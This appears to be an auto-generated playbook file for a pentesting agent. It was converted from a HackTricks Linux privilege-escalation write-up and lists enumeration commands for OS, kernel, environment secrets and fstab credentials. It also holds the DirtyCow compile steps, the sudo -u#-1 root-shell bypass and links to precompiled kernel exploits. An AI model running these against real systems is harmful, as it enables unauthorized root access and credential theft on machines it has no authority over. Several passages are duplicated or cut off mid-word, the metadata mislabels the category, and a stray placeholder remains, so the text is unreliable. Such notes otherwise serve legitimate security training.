---
id: challenge-linux-privilege-escalation-d494a4
name: Linux Privilege Escalation
description: In a directory, the bit for "execute" implies that the user affected can "cd" into the folder.\ The "read" bit implies the user can list the files, and the "write" bit implies the user can delete and create new files.
category: web
triggers: [linux privilege escalation, path_traversal, unknown, linux, privilege, escalation]
tools: [nmap, curl, wget, netcat, socat, python, gdb, strings, file, tcpdump, john, openssl, strace, git, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-02805b20fe1d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Linux Privilege Escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-02805b20fe1d.json` (`TECH-274096FB89FA7509`)
**Source validation:** `imported`

## When to use

- Linux Privilege Escalation
- path_traversal
- Unknown

## Steps

### 1. OS info

Let's start gaining some knowledge of the OS running

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### 2. Path

If you have write permissions on any folder inside the PATH variable you may be able to hijack some libraries or binaries:

```bash
echo $PATH
```

### 3. Env info

Interesting information, passwords or API keys in the environment variables?

```bash
(env || set) 2>/dev/null
```

### 4. Kernel exploits

Check the kernel version and if there is some exploit that can be used to escalate privileges You can find a good vulnerable kernel list and some already compiled exploits here: https://github.com/lucyoa/kernel-exploits and exploitdb sploits.\ Other sites where you can find some compiled exploits: https://github.com/bwbwbwbw/linux-exploit-binaries, https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack To extract all the vulnerable kernel versions from that web you can do: Tools that c

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

### 5. Kernel exploits (command 2)

Check the kernel version and if there is some exploit that can be used to escalate privileges You can find a good vulnerable kernel list and some already compiled exploits here: https://github.com/lucyoa/kernel-exploits and exploitdb sploits.\ Other sites where you can find some compiled exploits: https://github.com/bwbwbwbw/linux-exploit-binaries, https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack To extract all the vulnerable kernel versions from that web you can do: Tools that c

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

### 6. CVE-2016-5195 (DirtyCow)

Linux Privilege Escalation - Linux Kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### 7. Sudo version

Based on the vulnerable sudo versions that appear in: You can check if the sudo version is vulnerable using this grep.

```bash
searchsploit sudo
```

### 8. Sudo version (command 2)

Based on the vulnerable sudo versions that appear in: You can check if the sudo version is vulnerable using this grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### 9. sudo < v1.28

From @sickrov

**Expected:** sudo -u#-1 /bin/bash

### 10. Dmesg signature verification failed

Check smasher2 box of HTB for an example of how this vuln could be exploited

```bash
dmesg 2>/dev/null | grep "signature"
```

### 11. Drives

Check what is mounted and unmounted, where and why. If anything is unmounted you could try to mount it and check for private info

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

### 12. Useful software

Enumerate useful binaries Also, check if any compiler is installed. This is useful if you need to use some kernel exploit as it's recommended to compile it in the machine where you are going to use it (or in one similar)

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

## Placeholders to review

`README`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
